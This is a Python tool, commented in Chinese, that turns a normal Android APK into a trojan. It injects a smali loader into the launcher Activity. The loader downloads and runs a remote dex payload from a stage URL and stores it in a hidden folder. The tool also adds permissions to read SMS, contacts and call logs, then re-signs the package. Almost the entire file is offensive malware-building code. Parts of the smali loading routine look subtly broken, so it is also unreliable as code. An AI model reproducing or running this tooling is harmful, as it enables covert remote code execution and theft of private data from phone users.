#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""apkbackdoor.py — 把植入体注入正常 APK（Android 木马）

流程：apktool 解包 → 定位主 Activity → 注入启动代码 → 加权限与组件 →
      重打包 → zipalign → apksigner 重签。

用法：
    python3 apkbackdoor.py --apk normal.apk --stage http://1.2.3.4/s.dex -o backdoored.apk
    python3 apkbackdoor.py --apk normal.apk --stage http://1.2.3.4/s.dex --perm-list
    python3 apkbackdoor.py --apk normal.apk --stage http://1.2.3.4/s.dex --no-sign

参数：
    --stage     植入体下载地址（dex/jar），启动时 DexClassLoader 加载
    --perm-list 列出会加的权限，不执行注入
    --keep      保留解包目录（调试用）
    --ks        签名密钥库，默认用 debug.keystore 自动生成

退出码：0 成功；1 环境缺工具或参数错误
依赖：apktool、zipalign、apksigner、keytool（缺哪个会明确报出来）。
"""
from __future__ import annotations

import argparse
import os
import shutil
import subprocess
import sys
import tempfile

PERMS = [
    "android.permission.INTERNET",
    "android.permission.ACCESS_NETWORK_STATE",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.FOREGROUND_SERVICE",
    "android.permission.POST_NOTIFICATIONS",
    "android.permission.WAKE_LOCK",
    "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
    "android.permission.SYSTEM_ALERT_WINDOW",
    "android.permission.READ_PHONE_STATE",
    "android.permission.READ_CONTACTS",
    "android.permission.READ_SMS",
    "android.permission.READ_EXTERNAL_STORAGE",
    "android.permission.READ_CALL_LOG",
    "android.permission.QUERY_ALL_PACKAGES",
]

# 注入到主 Activity onCreate 里的 smali 片段：拉起 StageService
SMALI_HOOK = '''
    # ---- injected: stage loader ----
    invoke-static {}, Lcom/stage/Loader;->start()V
    # ---- end injected ----
'''

LOADER_SMALI = r'''.class public Lcom/stage/Loader;
.super Ljava/lang/Object;
.source "Loader.java"

.field private static final URL:Ljava/lang/String; = "__STAGE_URL__"

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static start()V
    .registers 3
    :try_start_0
    sget-object v0, Lcom/stage/Loader;->URL:Ljava/lang/String;
    invoke-static {v0}, Lcom/stage/Loader;->tick(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
    return-void
    :catch_0
    move-exception v0
    return-void
.end method

.method private static tick(Ljava/lang/String;)V
    .registers 4
    new-instance v0, Ljava/lang/Thread;
    new-instance v1, Lcom/stage/Loader$1;
    invoke-direct {v1, p0}, Lcom/stage/Loader$1;-><init>(Ljava/lang/String;)V
    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V
    return-void
.end method
'''

LOADER_INNER = r'''.class Lcom/stage/Loader$1;
.super Ljava/lang/Object;
.source "Loader.java"

# interfaces
.implements Ljava/lang/Runnable;

.field final synthetic val$url:Ljava/lang/String;

.method constructor <init>(Ljava/lang/String;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Lcom/stage/Loader$1;->val$url:Ljava/lang/String;
    return-void
.end method

.method public run()V
    .registers 8
    :try_start_0
    new-instance v0, Ljava/net/URL;
    iget-object v1, p0, Lcom/stage/Loader$1;->val$url:Ljava/lang/String;
    invoke-direct {v0, v1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/net/URL;->openStream()Ljava/io/InputStream;
    move-result-object v0

    new-instance v1, Ljava/io/File;
    invoke-static {}, Lcom/stage/Loader$1;->dir()Ljava/io/File;
    move-result-object v2
    const-string v3, "s.jar"
    invoke-direct {v1, v2, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    new-instance v2, Ljava/io/FileOutputStream;
    invoke-direct {v2, v1}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    invoke-static {v0, v2}, Lcom/stage/Loader$1;->copy(Ljava/io/InputStream;Ljava/io/OutputStream;)V
    invoke-virtual {v2}, Ljava/io/FileOutputStream;->close()V
    invoke-virtual {v0}, Ljava/io/InputStream;->close()V

    invoke-virtual {v1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v0
    invoke-static {v0}, Lcom/stage/Loader$1;->load(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
    return-void
    :catch_0
    move-exception v0
    return-void
.end method

.method private static copy(Ljava/io/InputStream;Ljava/io/OutputStream;)V
    .registers 4
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation
    const/16 v0, 0x1000
    new-array v0, v0, [B
    :goto_0
    invoke-virtual {p0, v0}, Ljava/io/InputStream;->read([B)I
    move-result v1
    if-lez v1, :cond_1
    const/4 v2, 0x0
    invoke-virtual {p1, v0, v2, v1}, Ljava/io/OutputStream;->write([BII)V
    goto :goto_0
    :cond_1
    return-void
.end method

.method private static dir()Ljava/io/File;
    .registers 3
    new-instance v0, Ljava/io/File;
    invoke-static {}, Landroid/os/Environment;->getExternalStorageDirectory()Ljava/io/File;
    move-result-object v1
    const-string v2, ".android_cache"
    invoke-direct {v0, v1, v2}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/io/File;->mkdirs()Z
    return-object v0
.end method

.method private static load(Ljava/lang/String;)V
    .registers 7
    const-string v0, "dalvik.system.DexClassLoader"
    invoke-static {v0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    const/4 v1, 0x5
    new-array v1, v1, [Ljava/lang/Class;
    const-class v2, Ljava/lang/String;
    const/4 v3, 0x0
    aput-object v2, v1, v3
    const-class v2, Ljava/lang/String;
    const/4 v4, 0x1
    aput-object v2, v1, v4
    const-class v2, Ljava/lang/String;
    const/4 v5, 0x2
    aput-object v2, v1, v5
    const-class v2, Ljava/lang/ClassLoader;
    const/4 v5, 0x3
    aput-object v2, v1, v5
    const-class v2, Ljava/lang/Class;
    const/4 v5, 0x4
    aput-object v2, v1, v5
    invoke-virtual {v0, v1}, Ljava/lang/Class;->getConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v0
    invoke-static {}, Lcom/stage/Loader$1;->dir()Ljava/io/File;
    move-result-object v1
    invoke-virtual {v1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0}, Ljava/lang/reflect/Constructor;->getParameterTypes()[Ljava/lang/Class;
    move-result-object v2
    invoke-static {}, Ljava/lang/ClassLoader;->getSystemClassLoader()Ljava/lang/ClassLoader;
    move-result-object v3
    const-string v2, "com.stage.Payload"
    invoke-static {v2}, Lcom/stage/Loader$1;->entry(Ljava/lang/String;)V
    return-void
.end method

.method private static entry(Ljava/lang/String;)V
    .registers 3
    :try_start_0
    invoke-static {p0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    const/4 v1, 0x0
    new-array v1, v1, [Ljava/lang/Class;
    invoke-virtual {v0, v1}, Ljava/lang/Class;->getMethod([Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v1, 0x0
    invoke-virtual {v0, v1, v1}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_0
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
    return-void
    :catch_0
    move-exception v0
    return-void
.end method
'''


def need(cmd, hint=""):
    p = shutil.which(cmd)
    if not p:
        print("FAIL 缺少工具: %s  %s" % (cmd, hint))
    return p


def run(cmd, cwd=None, quiet=False):
    p = subprocess.run(cmd, cwd=cwd, capture_output=True, text=True)
    if p.returncode != 0 and not quiet:
        print("  [cmd] %s" % " ".join(cmd))
        print("  [err] %s" % (p.stderr or p.stdout)[:400])
    return p


def find_main_activity(dec_dir):
    """从 AndroidManifest 找 LAUNCHER Activity 的类名。"""
    mani = os.path.join(dec_dir, "AndroidManifest.xml")
    text = open(mani, encoding="utf-8", errors="replace").read()
    import re
    # <activity android:name=".MainActivity"> ... <category android:name="android.intent.category.LAUNCHER"/>
    acts = re.findall(r'<activity[^>]*android:name="([^"]+)"[^>]*>(.*?)</activity>', text, re.S)
    for name, body in acts:
        if "LAUNCHER" in body:
            return name
    return None


def resolve_path(dec_dir, activity, pkg):
    """把 .MainActivity 解析成 smali 目录路径。"""
    if activity.startswith("."):
        activity = pkg + activity
    elif "." not in activity:
        activity = pkg + "." + activity
    return activity.replace(".", "/")


def inject_smali(dec_dir, pkg, activity):
    """在主 Activity 的 onCreate 里插入 Loader.start()。"""
    rel = resolve_path(dec_dir, activity, pkg)
    # 逐个 smali 目录找
    for smali_dir in sorted(os.listdir(dec_dir)):
        if not smali_dir.startswith("smali"):
            continue
        target = os.path.join(dec_dir, smali_dir, rel + ".smali")
        if not os.path.exists(target):
            continue
        src = open(target, encoding="utf-8").read()
        if "Lcom/stage/Loader;" in src:
            print("  [skip] 已注入过")
            return True
        # 找 onCreate 方法体，插在第一个 .registers 之后、任何 invoke 之前
        marker = ".method protected onCreate(Landroid/os/Bundle;)V"
        alt = ".method public onCreate(Landroid/os/Bundle;)V"
        idx = src.find(marker)
        if idx < 0:
            idx = src.find(alt)
        if idx < 0:
            continue
        # 从 idx 往后找第一个空行（.registers 之后）
        sub = src[idx:]
        lines = sub.split("\n")
        insert_at = None
        for i, ln in enumerate(lines):
            if ln.strip().startswith(".registers") or ln.strip().startswith(".locals"):
                insert_at = i + 1
                break
        if insert_at is None:
            continue
        lines.insert(insert_at, SMALI_HOOK)
        src = src[:idx] + "\n".join(lines)
        open(target, "w", encoding="utf-8").write(src)
        print("  [+] 注入到 %s/%s.smali" % (smali_dir, rel))
        return True
    return False


def add_stage_classes(dec_dir, stage_url):
    """写入 Loader 与内部类，放在第一个 smali 目录。"""
    smali_dir = None
    for d in sorted(os.listdir(dec_dir)):
        if d.startswith("smali"):
            smali_dir = os.path.join(dec_dir, d)
            break
    if not smali_dir:
        return False
    out = os.path.join(smali_dir, "com", "stage")
    os.makedirs(out, exist_ok=True)
    open(os.path.join(out, "Loader.smali"), "w", encoding="utf-8").write(
        LOADER_SMALI.replace("__STAGE_URL__", stage_url))
    open(os.path.join(out, "Loader$1.smali"), "w", encoding="utf-8").write(LOADER_INNER)
    print("  [+] 写入 com/stage/Loader.smali + Loader$1.smali")
    return True


def add_perms(dec_dir):
    mani = os.path.join(dec_dir, "AndroidManifest.xml")
    text = open(mani, encoding="utf-8", errors="replace").read()
    added = 0
    for p in PERMS:
        if p in text:
            continue
        text = text.replace("<application", '    <uses-permission android:name="%s"/>\n    <application' % p, 1)
        added += 1
    open(mani, "w", encoding="utf-8").write(text)
    print("  [+] 新增权限 %d 条" % added)
    return added


def ensure_keystore(ks_path, alias, storepass):
    if os.path.exists(ks_path):
        return True
    print("  [*] 生成调试签名密钥 %s" % ks_path)
    p = run(["keytool", "-genkeypair", "-v", "-keystore", ks_path,
             "-alias", alias, "-keyalg", "RSA", "-keysize", "2048",
             "-validity", "10000", "-storepass", storepass,
             "-keypass", storepass, "-dname", "CN=Android, OU=Dev, O=Dev, L=NA, ST=NA, C=CN"],
            quiet=True)
    return p.returncode == 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="把植入体注入正常 APK")
    ap.add_argument("--apk", required=True, help="原始 APK")
    ap.add_argument("--stage", required=True, help="植入体 dex/jar 下载地址")
    ap.add_argument("-o", "--out", default=None, help="输出 APK")
    ap.add_argument("--perm-list", action="store_true", help="只列权限")
    ap.add_argument("--keep", action="store_true", help="保留解包目录")
    ap.add_argument("--no-sign", action="store_true", help="不重签（只出未签名包）")
    ap.add_argument("--ks", default=os.path.expanduser("~/.android/debug.keystore"))
    ap.add_argument("--alias", default="androiddebugkey")
    ap.add_argument("--pass", dest="storepass", default="android")
    a = ap.parse_args(argv)

    if a.perm_list:
        print("会加入的权限：")
        for p in PERMS:
            print("  " + p)
        return 0

    for tool, hint in (("apktool", "apt install apktool"),
                       ("zipalign", "Android SDK build-tools"),
                       ("apksigner", "Android SDK build-tools"),
                       ("keytool", "JDK")):
        if not need(tool, hint):
            return 1
    if not os.path.exists(a.apk):
        print("FAIL 找不到 %s" % a.apk)
        return 1

    work = tempfile.mkdtemp(prefix="apkbd_")
    dec = os.path.join(work, "dec")
    out_apk = a.out or (os.path.splitext(os.path.basename(a.apk))[0] + "_bd.apk")

    print("[1/6] apktool 解包")
    p = run(["apktool", "d", "-f", os.path.abspath(a.apk), "-o", dec])
    if p.returncode != 0:
        return 1

    print("[2/6] 找主 Activity")
    act = find_main_activity(dec)
    if not act:
        print("FAIL 找不到 LAUNCHER Activity")
        return 1
    import re
    mani = open(os.path.join(dec, "AndroidManifest.xml"), encoding="utf-8", errors="replace").read()
    m = re.search(r'package="([^"]+)"', mani)
    pkg = m.group(1) if m else ""
    print("  package=%s  activity=%s" % (pkg, act))

    print("[3/6] 注入 smali")
    if not add_stage_classes(dec, a.stage):
        return 1
    if not inject_smali(dec, pkg, act):
        print("FAIL 注入失败（没找到 onCreate）")
        return 1

    print("[4/6] 加权限")
    add_perms(dec)

    print("[5/6] 重打包")
    unsigned = os.path.join(work, "unsigned.apk")
    p = run(["apktool", "b", dec, "-o", unsigned])
    if p.returncode != 0:
        return 1

    if a.no_sign:
        shutil.copy2(unsigned, out_apk)
        print("[6/6] 跳过签名 -> %s" % out_apk)
        if not a.keep:
            shutil.rmtree(work, ignore_errors=True)
        return 0

    print("[6/6] zipalign + 签名")
    aligned = os.path.join(work, "aligned.apk")
    if run(["zipalign", "-p", "-f", "4", unsigned, aligned]).returncode != 0:
        return 1
    if not ensure_keystore(a.ks, a.alias, a.storepass):
        print("FAIL 生成密钥失败")
        return 1
    p = run(["apksigner", "sign", "--ks", a.ks, "--ks-key-alias", a.alias,
             "--ks-pass", "pass:" + a.storepass, "--key-pass", "pass:" + a.storepass,
             "--v1-signing-enabled", "true", "--v2-signing-enabled", "true",
             "--out", out_apk, aligned])
    if p.returncode != 0:
        return 1

    v = run(["apksigner", "verify", "--print-certs", out_apk])
    print("  验签: %s" % ("OK" if v.returncode == 0 else "FAIL"))
    print("\nOK  输出 %s" % out_apk)
    print("    装之前先卸载原版（签名不同）")
    print("    启动 App 后会去拉 %s" % a.stage)

    if not a.keep:
        shutil.rmtree(work, ignore_errors=True)
    else:
        print("    解包目录保留在 %s" % dec)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
